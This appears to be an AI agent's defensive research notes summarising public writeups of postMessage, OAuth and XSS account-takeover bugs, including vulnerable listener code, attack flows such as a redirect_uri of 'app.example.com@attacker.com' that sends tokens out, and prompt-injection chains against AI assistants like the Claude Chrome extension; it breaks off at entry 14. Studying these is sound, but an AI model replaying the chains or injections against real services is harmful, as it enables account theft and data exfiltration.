# Harvest Round 2D — New 2025–2026 writeups + leftovers

Date harvested: 2026-12-08. Method: `browser.search` (many queries) + `browser.open` on public pages only, no sign-in, no live testing, no real credentials. Defensive research only.

Reading status, stated honestly:
- **Read end to end (8):** Chess.com / XENOPS; Deniz OAuth SDK summary; naaaash `@` OAuth bypass; 52-HRTZ postMessage race lab; OpenCloud picker (dev.to, first 500 lines + search snippet for fix); Synack feeder175; foorw1nner `includes()`; Source_To_Sink AI chain (first 421 of 786 lines).
- **Search-snippet verified (not full-page read):** Parameter Labs / ChatGPT, ShadowPrompt / Koi, Salt MCP Dec 2026, Salt Oh-Auth, Salt OAuth+XSS, ChatGPT Atlas, Automattic Jetpack, PortSwigger labs, VS Code webview, Electron Notable/Discord, Web3Modal, DangerNeighbor, GitHub Heroku/Travis, Klue, GhostAction, HackerOne #821896 / #398054 / #499030, Toggl CVE-2026-82811. Details for these come from search-result text, not a completed page read.
- **Unverified / could not open:** the final batch of `browser.open` calls (Koi dex page, VS Code GHSA page, Salt press release, Asturhackers PortSwigger page) hit a 429 rate limit on 2026-12-08 and were NOT retried. Their entries below rest on search snippets only and are marked accordingly. No writeup was invented; where a primary URL was not returned verbatim, it is listed as "primary URL not retrieved".

---

## 1. Parameter Labs — "Do the Math: How We Took Over ChatGPT Accounts" (2026)

- **Title:** Do the Math: How We Took Over ChatGPT Accounts
- **Researcher:** Parameter Labs (writeup by Mukul Goyal, per secondary summary)
- **Year:** 2026 (reported 18 Oct 2026; fixed 26 Oct 2026; published 28 Oct 2026; $5,000 bounty, rated P1, raised from P2)
- **Source URL:** Primary Parameter Labs URL not retrieved verbatim in this harvest — do not cite a guessed URL. Secondary sources read via search: https://Richland.au/blog/a-chatgpt-share-link-could-run-code-in-your-session-postmessage-innerhtml-youtube-jsonp ; https://dev.to/lycore/a-chatgpt-share-link-could-hijack-accounts-4-postmessage-bugs-to-check-ao2 ; https://labs.cloudsecurityalliance.org/research/csa-research-note-chatgpt-share-link-session-hijack-20261031/
- **Flow:** A public ChatGPT share link contains (a) an interactive graph and (b) an HTML Preview. Opening the link (in the most automated version, no further click; in the stable version, one Preview click) loads MathLive in the main chatgpt.com page and runs attacker HTML in a sandboxed preview iframe. The preview posts messages to the MathLive listener in the parent; the parent renders attacker HTML; that HTML creates an unsandboxed `srcdoc` iframe inheriting chatgpt.com; a YouTube oEmbed JSONP callback bypasses CSP; JS runs as chatgpt.com and calls authenticated conversation APIs.
- **Vulnerable pattern (paraphrased):** A third-party library loaded into a trusted page installs a message listener that accepts a state-changing setting (virtual-keyboard layout) from any sender, with an origin policy of `none`, and writes the supplied layout into the page as HTML.
- **Listener pattern:** `window.addEventListener('message', …)` in the main page, installed as a side effect of loading MathLive for graphs; dispatch keyed on `mathlive#virtual-keyboard-message`; no check of `event.origin` or `event.source` for the layout-setting action.
- **Origin check:** None for the relevant action (origin policy `none`).
- **Sink:** `innerHTML` assignment of the joined keyboard layout in the real chatgpt.com page; then an `<iframe srcdoc="…">` created without `sandbox`, inheriting the parent origin; then a `<script>` loaded from YouTube oEmbed with a `callback` parameter reflected into the response.
- **Impact:** JS execution in the signed-in victim's chatgpt.com session; list recent conversations, read a private conversation never shared, exfiltrate to an attacker server, call authenticated APIs as the victim. One-click / zero-click (link open only) account takeover.
- **Fix:** OpenAI fixed both web frontends on 26 Oct 2026 (cross-frame MathLive messages rejected), tightened CSP to remove the YouTube oEmbed exception, $5,000 bounty.
- **PATTERN it teaches:** THIRD-PARTY-LISTENER-IN-TRUSTED-PAGE — a library's listener is part of the host page's trust boundary; sandboxing the untrusted frame does not help if a listener in the trusted page will take orders from it. Also: SANITIZER-LOOKALIKE (`createHTML` Trusted Types wrapper that passed HTML through unchanged) and CSP-ALLOWLIST-JSONP-ESCAPE (an allowed host that reflects a callback parameter is a script source).

## 2. XENOPS — "The Last Writer Wins: A Chess.com Account Takeover via postMessage XSS" (2026)

- **Title:** The Last Writer Wins: A Chess.com Account Takeover via postMessage XSS
- **Researcher:** XENOPS (author not named in the page text retrieved)
- **Year:** 2026 (reported 27 Apr 2026; published 4 Sep 2026; confirmed fixed 31 Jul 2026; closed as duplicate, no bounty, one-month Diamond membership offered)
- **Source URL:** https://xenops.ae/blog/the-last-writer-wins
- **Flow:** Any page posts `SHOW_MESSAGE_MODAL` with an attacker `user` object to chess.com. The handler copies it into modal state with `Object.assign`. The modal's restricted branch renders `username` via `innerHTML` through `xssFilter`. The filter extracts `&-diagramtype:` HTML comments to placeholders, runs DOMPurify, then restores the raw comments — including a payload comment carrying `<img onerror>` and a `"` that breaks out of a `data-x` attribute. JS runs on chess.com; a POST to the set-new-password endpoint sets a password on Google/Apple-created accounts that never had one.
- **Vulnerable pattern (paraphrased):** An any-origin message handler bulk-copies an attacker-supplied object into UI state, and a field from that object reaches an HTML sink through a sanitizer whose last step re-inserts unsanitized input.
- **Listener pattern:** `window.addEventListener('message', n => { if (r?.event === 'SHOW_MESSAGE_MODAL') Object.assign(store().user, r.user); … })` — no origin, type, or field check; `isMessageable: false` + `notMessageableReasonCode: 2` selects the vulnerable rendering branch.
- **Origin check:** None in the vulnerable version. Fix adds `if (features.includes('postmessage_xss_hardening') && n.origin !== window.location.origin) return;` — note the fix itself is gated behind a feature flag, so it only holds while the flag is on.
- **Sink:** `innerHTML` in the message modal (`vr()` interpolating `%username%` as `<strong>${username}</strong>`), after `xssFilter` / DOMPurify 3.2.5.
- **Impact:** Same-origin XSS on chess.com in the victim's logged-in session; full account takeover via password-set on social-login accounts (no old password required); inbox, settings, anything without re-authentication.
- **Fix:** Origin check (flag-gated, see above); sanitizer split into plain-DOMPurify path `Vt` vs extract-and-restore path `Ut`, also flag-gated (`xss_filter_strip_diagram_comments`).
- **PATTERN it teaches:** SANITIZE-THEN-RESTORE / LAST-WRITER-WINS — sanitization is void if any later step writes raw input back over the sanitized string; the sanitizer must be the last writer. Also: OBJECT-ASSIGN-STATE-INJECTION (bulk-copying a message object into reactive state lets the sender choose which fields, and which branch, execute) and FLAG-GATED-FIX (a fix behind a feature flag is not a fix while the flag is off).

## 3. Koi Security — ShadowPrompt: Claude Chrome extension zero-click prompt injection (2026)

- **Title:** ShadowPrompt: Zero-Click Prompt Injection Chain in Anthropic's Claude Chrome Extension (per Koi dex page title: "ShadowPrompt: How Any Website Could Have Hijacked Claude's Chrome Extension")
- **Researcher:** Oren Yomtov, Koi Security
- **Year:** 2026 (disclosed to Anthropic 26–27 Dec 2025; extension fix v1.0.41 on 15 Jan 2026; Arkose fix 19 Feb 2026; Koi retest verified 24 Feb 2026; public 26 Mar 2026)
- **Source URL:** https://dex.koi.security/ (Koi dex listing; full original article URL not retrieved verbatim — secondary: https://thehackernews.com/2026/03/claude-extension-flaw-enabled-zero.html ; https://blog.rottenwifi.com/shadowprompt-explained-how-a-claude-chrome-extension-flaw-enabled-zero-click-prompt-injection/ ) — search-snippet verified only; the direct open of the Koi page hit the 429 limit and was not retried.
- **Flow:** Victim visits any attacker page (no click). The page embeds the old Arkose Labs CAPTCHA component from `a-cdn.claude.ai` in a hidden iframe, posts an XSS payload to it via postMessage, gets JS execution on that subdomain, and that script sends an `onboarding_task` prompt message to the Claude Chrome extension. The extension trusts any `*.claude.ai` origin, so it executes the prompt as if the user typed it.
- **Vulnerable pattern (paraphrased):** Two flaws chained: (a) an extension allowlist that trusts a whole wildcard subdomain family instead of one exact origin; (b) a third-party component on one of those subdomains that renders postMessage data as raw HTML without origin validation.
- **Listener pattern:** Extension `postMessage` listener accepting messages from any origin matching `*.claude.ai`; Arkose component listener accepting postMessage data with no `event.origin` check and rendering it via `dangerouslySetInnerHTML`.
- **Origin check:** Wildcard `*.claude.ai` (extension) — passes for the attacker-controlled-by-XSS subdomain; none (Arkose component).
- **Sink:** `dangerouslySetInnerHTML` in the Arkose component; then the extension's prompt-execution channel (`onboarding_task` message with a `prompt` parameter, via `chrome.runtime.sendMessage` / postMessage bridge).
- **Impact:** Zero-click prompt injection into Claude in Chrome for 3M+ users pre-1.0.41; attacker prompts executed as user-authored, with reported potential for token theft, reading conversation history / email, and sending email as the user.
- **Fix:** Extension 1.0.41 enforces an exact-origin check on `https://claude.ai`; Arkose patched the CAPTCHA XSS on 19 Feb 2026.
- **PATTERN it teaches:** WILDCARD-SUBDOMAIN-TRUST-IS-NOT-EXACT-ORIGIN — `*.trusted.example` trusts every subdomain, including one hosting a vulnerable third-party component; a trusted subdomain is only as safe as its weakest component. Also: PROMPT-AS-PRIVILEGED-CHANNEL — an AI agent's prompt input must be authenticated as user-authored, not merely as arriving from a trusted origin.

## 4. zerox80 — OpenCloud file picker forged selections (2026)

- **Title:** A missing sender check let a foreign page forge OpenCloud's file picker selections
- **Researcher:** zerox80 (dev.to handle)
- **Year:** 2026 (before 5 Nov 2026; fixed in PR #4289; patched releases 8.2.2, 7.1.6, 4.2.3)
- **Source URL:** https://dev.to/zerox80/a-missing-sender-check-let-a-foreign-page-forge-openclouds-file-picker-selections-cfk
- **Flow:** Victim is signed into OpenCloud and opens Copy to / Move to / Save as, which embeds OpenCloud's own files UI in an iframe (`?embed=true`) and waits for a postMessage selection. A foreign page (e.g. `http://127.0.0.1:8765`) posts a forged `opencloud-embed:select` message with attacker-chosen destination resources (and a file name for Save as). The modal calls its callback, which performs a WebDAV copy/move/save in the victim's session to the attacker-chosen folder.
- **Vulnerable pattern (paraphrased):** A modal's message handler authenticates a message by its routing name only (`data.name`), which is sender-controlled, and then treats the message as a user selection driving a state-changing server operation.
- **Listener pattern:** `const onLocationPick = ({ data }: MessageEvent) => { if (data.name !== 'opencloud-embed:select') return; … callbackFn(resources, { fileName }) }` — destructures only `data`, never reads `event.origin` or `event.source`. Same shape in `FilePickerModal.vue` (`opencloud-embed:file-pick`) and cancel handlers.
- **Origin check:** None. (Separately, the embed-mode `messagesOrigin` config only sets the outbound `targetOrigin`; it does not restrict who may send to the parent. Delegated-auth origin config is a separate, related check.)
- **Sink:** Not an HTML sink — a privileged action sink: `callbackFn` → `onLocationPicked` → WebDAV COPY / MOVE / save-as, executed with the signed-in user's session. The frontend is a confused deputy.
- **Impact:** A foreign page chooses the destination folder (and file name for Save as) of a signed-in user's file operation — files copied/moved/saved where the attacker wants, with no user pick.
- **Fix:** PR #4289, "verify the sender of postMessage events in picker modals and external apps" — 11 lines plus tests; patched in 8.2.2 / 7.1.6 / 4.2.3.
- **PATTERN it teaches:** NAME-TAG-IS-NOT-IDENTITY — `data.name` / `data.type` is a routing key written by the sender, never an identity check; a handler that only checks the name is a public API endpoint. Also: TARGETORIGIN-DOES-NOT-AUTHENTICATE-SENDER (setting `targetOrigin` correctly on send says nothing about who may send to you) and CHECK-`event.source`-BY-IDENTITY (for iframe-embedded UI, compare `event.source` to the known iframe's `contentWindow`, not just origin).

## 5. Salt Labs — "Registered Is Not Trusted": MCP OAuth one-click account takeovers (2026)

- **Title:** Salt Labs Research Shows How AI Integrations at Three Major Online Services Could Have Allowed One-Click Account Takeovers (blog: "Registered is not trusted — one-click account takeovers through MCP OAuth")
- **Researcher:** Salt Labs (Salt Security), VP Research Yaniv Balmas quoted
- **Year:** 2026 (published 1 Dec 2026; three unnamed services: a social platform, a payments provider, a cloud collaboration platform, together hundreds of millions of users; coordinated disclosure, companies unnamed at their request)
- **Source URL:** https://salt.security/press-releases/salt-labs-research-shows-how-ai-integrations-at-three-major-online-services-could-have-allowed-one-click-account-takeovers — search-snippet verified only; direct open hit the 429 limit, not retried. Blog URL given in the release as `salt.security/blog/registered-is-not-trusted-one-click-account-takeovers-through-mcp-oauth` (not opened; treat as reported, not verified).
- **Flow:** Attacker registers their own OAuth client via open Dynamic Client Registration (RFC 7591) on an MCP server, supplying their own redirect URI, and receives a valid `client_id`. They send the victim a malicious authorization link with that client. The victim clicks, signs into the real service, and — because of a second flaw at each service — the authorization code goes to the attacker, who swaps it for an access token.
- **Vulnerable pattern (paraphrased):** Open client registration is treated as trust: a self-registered client is inserted into the real sign-in flow, and the remaining controls (redirect validation, consent binding, CSRF protection) are the only things standing between registration and account access — and each service failed a different one.
- **Listener pattern:** Not a postMessage listener; an OAuth authorization-server flow. Included because it is the MCP-OAuth counterpart to the postMessage token-delivery patterns: the token/code delivery channel is the redirect, and the trust decision is the registration.
- **Origin check:** N/A as a postMessage check. The analogous check is redirect-URI validation: case 1 accepted a URL with the trusted name embedded (substring check on the URL, host never validated); case 2 consent could be submitted cross-site (no CSRF protection on the consent step); case 3 an earlier approval of the official AI integration was applied to the attacker's application (consent not bound to the specific client).
- **Sink:** The authorization-code delivery (redirect to attacker URI) and the token endpoint (code-for-token exchange by the attacker). PKCE does not help: it protects against a third party intercepting the code, not against the party who started the flow.
- **Impact:** One-click account takeover at three major services — read confidential files, create external share links, upload files, act with the victim's permissions (per service, as described by Salt; no observed exploitation claimed).
- **Fix (recommended by Salt):** Turn off open registration where the client set is known; treat every self-registered client as untrusted; validate redirect URIs by exact match with a real URL parser; tie each consent to the specific application; protect the consent step against CSRF. The MCP authorization spec (25 Nov 2025) now recommends Client ID Metadata Documents, with DCR as fallback — but a metadata document can also be hosted by an attacker, so it supplies a basis for a trust decision, not the decision itself.
- **PATTERN it teaches:** REGISTRATION-IS-NOT-TRUST — a successful DCR registration proves only that the client can call an API; it says nothing about who runs it. Also: CONSENT-MUST-BE-BOUND-TO-CLIENT (an approval for app A must not authorize app B) and SUBSTRING-REDIRECT-CHECK (same string-matching failure as `includes()` origin checks, applied to redirect URIs).

## 6. Salt Labs — "Oh-Auth": OAuth account takeovers at Grammarly, Vidio, Bukalapak (2023, trilogy part 3)

- **Title:** Oh-Auth — Abusing OAuth to take over millions of accounts
- **Researcher:** Salt Labs (Salt Security)
- **Year:** 2023 (blog series; part 3 of a trilogy after Booking.com and Expo)
- **Source URL:** https://securityboulevard.com/2023/10/oh-auth-abusing-oauth-to-take-over-millions-of-accounts/ — search-snippet verified only.
- **Flow:** Per the summary, a new attack method on the social sign-in / OAuth implementation at Grammarly, Vidio and Bukalapak let an attacker leak credentials / access tokens and take over accounts. (Full mechanism not in the retrieved snippet — do not elaborate beyond this.)
- **Vulnerable pattern (paraphrased):** OAuth implementation flaws in access-token verification on the social sign-in path; the fix is described as "one line of code away" (per the source summary).
- **Listener pattern:** Not established from the retrieved snippet — unverified.
- **Origin check:** Not established from the retrieved snippet — unverified.
- **Sink:** Access-token / credential leakage leading to account takeover (per summary).
- **Impact:** Millions of accounts across the three named services susceptible (per Salt's claim in the summary); identity theft, financial fraud, access to credit cards listed as potential consequences.
- **Fix:** Per the source summary, a one-line fix; exact change not retrieved — unverified.
- **PATTERN it teaches:** OAUTH-TOKEN-VERIFICATION-MUST-BE-SERVER-SIDE-AND-EXACT — token verification shortcuts on the login path are a standing ATO class; treat any OAuth writeup whose mechanism is not fully retrieved as a pointer for a follow-up full read, not as a pattern source. (Follow-up needed: open the full Salt blog.)

## 7. Salt Labs — OAuth+XSS: Hotjar and Business Insider (2024)

- **Title:** OAuth+XSS attack (Salt Labs research, reported via Dark Reading 29 Jul 2024)
- **Researcher:** Salt Labs (Salt Security)
- **Year:** 2024 (Hotjar issue reported 20 Mar 2024; Business Insider issue also 2024; published 29 Jul 2024; both reported fixed/mitigated)
- **Source URL:** Secondary summary: https://blog.rottenwifi.com/oauthxss-attack-what-the-2024-account-takeover-research-means-in-2026/ — search-snippet verified only. Primary Salt/Dark Reading URLs not retrieved verbatim.
- **Flow:** Hotjar: social login via Google OAuth redirected the browser to a Hotjar URL containing authentication material, in a way Salt said could be abused. Business Insider: a mobile-authentication flow redirected from a browser-authenticated session to an endpoint that accepted/reflected authentication-related parameters and was vulnerable to XSS. An attacker could deliver a valid-looking link (email/text/forum) and take over the account.
- **Vulnerable pattern (paraphrased):** XSS becomes an account-takeover primitive when OAuth codes/tokens, redirects, popups, mobile endpoints or browser messages are handled insecurely alongside it — the chain, not a single bug, is the vulnerability.
- **Listener pattern:** Not established from the retrieved snippet — unverified (cross-window messaging is listed among the audit priorities, but no specific listener is quoted).
- **Origin check:** Not established — unverified.
- **Sink:** XSS sink on the auth-material-bearing page/endpoint (Hotjar redirect URL; Business Insider mobile endpoint reflecting auth parameters).
- **Impact:** Account takeover via a single malicious link; Hotjar data at risk included names, emails, addresses, private messages, bank details and in some circumstances credentials (per Salt, via the summary).
- **Fix:** Reported fixed/mitigated by the vendors per the cited disclosures; no evidence of mass compromise or of the flaws remaining live as of 2026 (per summary).
- **PATTERN it teaches:** OAUTH-PLUS-XSS-CHAINING — audit XSS, redirect handling, code/PKCE/state/nonce, cookies, CSP, mobile flows and cross-window messaging together; a reflected-XSS on a page that also carries auth material is an ATO, not a low-severity XSS.

## 8. 52-HRTZ — "A Dance of Two Messages": postMessage race condition (lab reconstruction of Sammouda / Meta)

- **Title:** A Dance of Two Messages: Stealing an access_token with a postMessage Race Condition
- **Researcher:** 52-HRTZ (lab reconstruction); original technique by Youssef Sammouda (@samm0uda), Critical Thinking Ep. 58; original writeup ysamm.com "More secure Facebook Canvas Part 2"
- **Year:** Lab writeup undated in the retrieved page (recent; crawled 2026-12-08); original Meta bug 2022 (Sammouda Part 2, Mar 2022)
- **Source URL:** https://github.com/52-HRTZ/security-writeups/blob/main/postmessage-race-writeup-en.md ; lab: https://github.com/52-HRTZ/postmessage-race-lab
- **Flow:** An OAuth-style popup holds a shared mutable variable `k` (the token destination). Attacker sends `getToken` with the allowed origin string (`http://localhost:5000`), which passes an async allowlist fetch; before the send, attacker sends `register` with their own origin (`http://localhost:4000`), flipping `k`. The check passed for `5000`, but the token is posted with `targetOrigin = k = 4000`, so the browser delivers it to the attacker.
- **Vulnerable pattern (paraphrased):** The value that is checked and the value that is used drift apart: a shared, mutable destination is re-read at send time, after an asynchronous check, and a second message can change it inside the gap.
- **Listener pattern:** `addEventListener("message", async (event) => { const m = JSON.parse(event.data); if (m.type === "register") { k = m.appOrigin; return; } if (m.type === "getToken") { k = m.appOrigin; const allowed = await fetch("/api/authorize?origin=" + k)…; if (!allowed) return; window.opener.postMessage({token, state}, k); } })` — never checks `event.origin`; compares the payload-supplied `appOrigin` string against the allowlist and reuses that string as the destination.
- **Origin check:** None on `event.origin`. The only check is an async server check on the payload string `m.appOrigin` — attacker-controlled data, not browser-stamped provenance.
- **Sink:** `window.opener.postMessage(JSON.stringify({token, state}), k)` — the token delivery itself; the sink is the re-read of `k`.
- **Impact:** First-party `access_token` theft → account takeover (Meta, in the original). In the lab, token delivered to a non-allowed origin despite the allowlist.
- **Fix:** Trust `event.origin` (browser-set, unforgeable), check it synchronously against an exact allowlist set, and post to that same checked origin value held in a local (not shared/mutable) variable; drop the shared state and the async gap. Meta's real fix was a lock variable (`s`); the lab fix is more fundamental.
- **PATTERN it teaches:** CHECKED-VALUE-MUST-EQUAL-USED-VALUE (TOCTOU over postMessage) — hunt with three questions: does the send destination come from `event.origin` or from stored/payload state? Is there async work between picking the destination and sending? Can a second message change the destination inside the gap? Three yeses = probable ATO. Also: PAYLOAD-ORIGIN-IS-NOT-EVENT-ORIGIN (a string inside `event.data` is attacker-controlled; only `event.origin` is browser-stamped).

## 9. naaaash — "How a Single @ Symbol Turned Into a 1-Click Account Takeover" (OAuth redirect_uri userinfo bypass)

- **Title:** How a Single @ Symbol Turned Into a 1-Click Account Takeover
- **Researcher:** naaaash (naaaash.github.io)
- **Year:** Undated in the retrieved page (recent; crawled 2026-12-08); target a large productivity platform, tens of millions of users, name redacted
- **Source URL:** https://naaaash.github.io/posts/oauth-redirect-bypass.html
- **Flow:** Attacker page opens the platform's OAuth login popup with `redirect_uri=https://app.example.com@attacker.com`, `client_id` of the first-party client, `response_type=token`, `mode=hidden`. The server string-matches the trusted domain, accepts, and returns an HTML page on its own origin that delivers the token via postMessage to `https://app.example.com@attacker.com`. The browser parses that target origin as `https://attacker.com` (userinfo stripped, host is after `@`), so the attacker's page receives the token. `mode=hidden` suppresses any consent screen; the popup closes in under a second.
- **Vulnerable pattern (paraphrased):** String-matching a redirect URI instead of parsing it: the server sees the trusted hostname anywhere in the string, while the browser resolves the actual host after the `@` userinfo separator.
- **Listener pattern:** Attacker's own `window.addEventListener('message', …)` collecting the token; on the server side, the delivery is `source.postMessage('{"type":"auth","detail":{"access_token":"…"}}', "https://app.example.com@attacker.com"); window.close();`
- **Origin check:** The vulnerability is on the *sender* side: the server's redirect_uri allowlist is a string scan, and the postMessage target origin is the unparsed attacker-supplied string. No `event.origin` issue on the receiver — the browser's own target-origin parsing is what delivers the token to the attacker.
- **Sink:** postMessage token delivery to a browser-parsed origin that differs from the server-validated string.
- **Impact:** One-click theft of a first-party OAuth access token with broad scopes (profile, private messages, stored files, connected services); full account compromise without the password; long-lived token, no rate limiting observed.
- **Fix:** Reject any `redirect_uri` containing `@` in the authority component; parse the URL properly and validate the extracted hostname against the allowlist. Retested against 48 bypass variants post-patch, all rejected.
- **PATTERN it teaches:** SERVER-AND-BROWSER-MUST-PARSE-THE-SAME-URL — any discrepancy between how the server interprets a URL and how the browser parses it (userinfo `@`, encoding, fragments, trailing dots) is a bug; validate parsed components, never substrings. Also: SILENT-FLOW-AMPLIFIES-REDIRECT-BUGS (`mode=hidden` / silent renewal removes the consent screen that might otherwise interrupt the theft).

## 10. Deniz Genc (summary of a dev.to writeup) — OAuth SDK accepted forged postMessage logins (2026)

- **Title:** OAuth SDK accepted forged postMessage logins via missing origin check and predictable IDs
- **Researcher:** Author of the underlying dev.to writeup (name not in the retrieved summary); summarized by Deniz Genc
- **Year:** 2026 (published 28 Aug 2026); SDK and vendor unnamed — author withholding the name pending patch/advisory
- **Source URL:** https://deniz.in/oauth-sdk-accepted-forged-postmessage-logins-via-missing-origin-check-and-predic — this is a summary page; the underlying dev.to writeup URL was not retrieved verbatim.
- **Flow:** Victim clicks Sign in with Google; a popup opens; the SDK registers a postMessage listener and waits for a login message tagged with a `payloadId`. A malicious page in another tab predicts the next `payloadId` (a module-level counter, incrementing by one) and calls `window.opener.postMessage()` with a forged login payload. The listener processes it as if it came from the real Google popup.
- **Vulnerable pattern (paraphrased):** A missing origin check combined with a predictable request correlator: either flaw alone is weaker; together, any other tab can forge a completed login.
- **Listener pattern:** Popup-result listener that takes the payload and forwards it onward without ever checking `event.origin`.
- **Origin check:** Absent. Notably, another package in the same SDK family validated origins correctly (compare `event.origin` to the expected endpoint, return early on mismatch) — the pattern existed in-house and was not applied to the OAuth extension.
- **Sink:** The login-completion handler that accepts the forged payload as a successful OAuth result (token/session establishment — exact sink not quoted in the summary).
- **Impact:** Forged login / account takeover via a cross-tab forged postMessage; attacker needs to guess nothing (sequential IDs are countable).
- **Fix:** Compare `event.origin` against the SDK's expected endpoint at the top of the listener and return early on mismatch; use cryptographically random request IDs instead of a sequential counter.
- **PATTERN it teaches:** PREDICTABLE-CORRELATOR-PLUS-NO-ORIGIN-CHECK — async OAuth/popup flows must correlate responses with unguessable nonces (`crypto.randomUUID()` / random state), not counters; and INCONSISTENT-SECURITY-WITHIN-ONE-SDK (the weakest package in a family is the attacker's entry point — audit every package, not just the flagship).

## 11. foorw1nner — `includes()` origin bypass → DOM XSS, $250 (2026)

- **Title:** How a simple postMessage validation failure earned me a $250 reward for an XSS on the DOM
- **Researcher:** foorw1nner
- **Year:** 2026 (published 8 Sep 2026; resolved 3 Mar 2026; $250 via HackerOne; target redacted as redacted.com)
- **Source URL:** https://medium.com/%40foorw1nner/how-a-simple-postmessage-validation-flaw-led-to-dom-xss-dc56d4b6acfe
- **Flow:** The app's message listener checks `origin.hostname.includes(host)` against an allowlist (`redacted.com`, `global.com`). Attacker registers `redacted.com.mydomain.com` (a subdomain of their own domain, not of redacted.com) — the substring check passes. An accepted `REDIRECT` message then flows attacker-controlled `e.data.value.url` into `window.location.href`.
- **Vulnerable pattern (paraphrased):** Substring origin validation: the check answers "does this hostname contain the trusted string?" instead of "is this hostname the trusted host or a legitimate subdomain of it?"
- **Listener pattern:** `window.addEventListener("message", e => { if (e.data && acceptedMessages.includes(e.data.key)) { let origin = new URL(e.origin); if (parentHostNames.some(host => origin.hostname.includes(host))) { switch (e.data.key) { case "REDIRECT": window.location.href = e.data.value.url; } } } })`
- **Origin check:** Present but wrong: `origin.hostname.includes(host)` — bypassed by `redacted.com.mydomain.com`.
- **Sink:** `window.location.href = e.data.value.url` — navigation sink accepting a `javascript:` URL → DOM XSS.
- **Impact:** Arbitrary JS execution in the victim's origin context; access to sensitive DOM content, actions on behalf of the victim, potential account compromise.
- **Fix:** Exact origin/hostname matching (equality, or equality plus a verified subdomain suffix with a leading-dot boundary), and validation/sanitization of the URL before the navigation sink. (Exact fix wording not quoted in the writeup; the writeup's lesson is the comparison itself.)
- **PATTERN it teaches:** INCLUDES-IS-NOT-EQUALITY — `includes()` / `indexOf()` / `endsWith()` without a boundary on hostnames is bypassable by `trusted.example.attacker.com` (and by `eviltrusted.example` for suffix checks); always compare the parsed hostname for exact equality or a dot-bounded subdomain.

## 12. Synack (Mustafa Sanlı, SRT) — postMessage localStorage dump → admin ATO → root RCE (2026)

- **Title:** postMessage Account Takeover to RCE (Exploits Explained)
- **Researcher:** Mustafa Sanlı, Synack Red Team
- **Year:** 2026 (published 24 Nov 2026; vendor redacted as site.redacted)
- **Source URL:** https://www.synack.com/exploits-explained/postmessage-account-takeover-rce/
- **Flow:** A retired page `shell_inder/feeder175.html` (found via the Wayback Machine CDX index) loads unauthenticated and, on load, serializes all of `window.localStorage` and posts it to `window.opener` with targetOrigin `*`. An attacker page opens it as a popup; the victim's (or an AI support mailbox's auto-clicking browser's) admin session token, stored in localStorage, is delivered to the attacker. The attacker replays the token into their own localStorage, lands in the Admin Console, and uses the Remote Diagnostics feature (admin command execution as root) for RCE.
- **Vulnerable pattern (paraphrased):** A legacy/unlinked page that broadcasts its entire client-side storage to whoever opened it, with no check on the opener and a wildcard target origin — combined with auth tokens stored in localStorage.
- **Listener pattern:** Sender side: `window.opener.postMessage(responseEvent, "*")` on `load`, where `responseEvent.data.localStorageData = JSON.parse(JSON.stringify(window.localStorage))`. No receiver check exists because the sender never verifies the opener.
- **Origin check:** None on either side: no opener verification, targetOrigin `*`.
- **Sink:** The exfiltration channel itself (postMessage to `*`); downstream sink is the admin Remote Diagnostics command-execution feature.
- **Impact:** Stolen admin session (in the reported case, captured ~2 seconds after an email to an AI support mailbox that auto-clicks links, using a browser with an admin session); admin console access (users, roles, webhooks, audit logs); root command execution on production nodes (`whoami` → root, `eu1-node-01.prod`); reverse shell one command away.
- **Fix (per the writeup's checklist):** Never use `*` as targetOrigin; validate `event.origin` on receipt (allowlist); keep tokens out of localStorage (HttpOnly, Secure, SameSite cookies); add frame-ancestors CSP + Cross-Origin-Opener-Policy; treat admin maintenance features as RCE (audit, rate-limit, step-up auth); retire dead pages.
- **PATTERN it teaches:** DEAD-PAGE-BROADCAST — retired/unlinked pages keep their old postMessage behaviour and get less security attention; enumerate them via Wayback CDX and audit their senders. Also: OPENER-IS-AN-ATTACKER (any page that opens your popup is the opener; `window.opener.postMessage(…, "*")` hands your storage to them) and TOKEN-IN-LOCALSTORAGE-AMPLIFIES-EVERYTHING.

## 13. Source_To_Sink — postMessage + AI prompt injection + `window.name` sandbox escape (2026)

- **Title:** PostMessage Misconfiguration + AI Prompt Injection + Sandbox Escape = XSS & Data Exfiltration
- **Researcher:** Source_To_Sink
- **Year:** 2026 (published 11 Mar 2026; target AI assistant platform redacted, preview iframe on a CloudFront distribution)
- **Source URL:** https://infosecwriteups.com/postmessage-misconfiguration-ai-prompt-injection-sandbox-escape-xss-data-exfiltration-d1d29821a2de — read to line 421 of 786; remainder (later PoC / remediation, if any) not read.
- **Flow:** Victim visits attacker `first.html`, which sets `window.name = "Baymax"` and opens `second.html`. `second.html` calls `window.open(target-chat-URL-with-prompt-injection-q-param, "Baymax")`, navigating the first window to the AI platform (prompt injection via the `q` URL parameter forces the AI to render HTML in the sandboxed preview iframe). `second.html` now holds an opener reference to the target window and reaches its sandboxed iframe via `window.opener.frames[0]`; it posts a `start-received` message with a `<script>` tag; the iframe accepts it (no origin check) and renders it; the injected script reads conversation content and posts it back via `postMessage("*")` on an interval.
- **Vulnerable pattern (paraphrased):** Both directions of the same channel are wildcard: the sandboxed iframe sends rendered content to the parent with `*` and accepts render instructions from any origin; the sandbox is then escaped not by breaking the sandbox, but by obtaining a window reference to the iframe through `window.name` persistence across navigations.
- **Listener pattern:** Iframe: `window.addEventListener("message", (event) => { if (event.data.type === "start-received") renderContent(event.data.input, event.data.language); })` — no origin validation. Sender: `window.parent.postMessage({type: "docbody", body: htmlBody}, "*")`.
- **Origin check:** None on receipt; `*` on send — both misconfigurations exploited.
- **Sink:** The iframe's HTML renderer (`renderContent` on `event.data.input`) — script execution inside the sandboxed iframe, then `document.body.innerHTML` read-out of AI conversation content.
- **Impact:** XSS inside the preview context plus persistent, interval-based exfiltration of sensitive data from AI conversations (uploaded documents, AI responses) to the attacker.
- **Fix:** Not established from the portion read (lines 0–421; fix/remediation section, if present later in the article, was not read) — unverified; the generic hardening is exact-origin checks on both sides of the channel and treating `window.name` as attacker-influenced.
- **PATTERN it teaches:** WINDOW-NAME-AS-WINDOW-REFERENCE — `window.name` persists across cross-origin navigations, so `window.open(url, knownName)` can hand an attacker page an opener/frames reference to a target window it could not otherwise reach; a sandboxed iframe is reachable if any window reference to it leaks. Also: PROMPT-INJECTION-AS-RENDER-TRIGGER (a `q` parameter that pre-fills and auto-submits a chat prompt turns a link into a render primitive) and BOTH-DIRECTIONS-WILDCARD (audit senders and receivers together).

## 14. ChatGPT Atlas — postMessage XSS on forums.openai.com → Mojo privileged APIs → OAuth token theft (2025)

- **Title:** (Research title not given in the retrieved snippet; the work is the Atlas / Comet follow-up research, pubdate 2025-12-02 in the FreshRSS mirror)
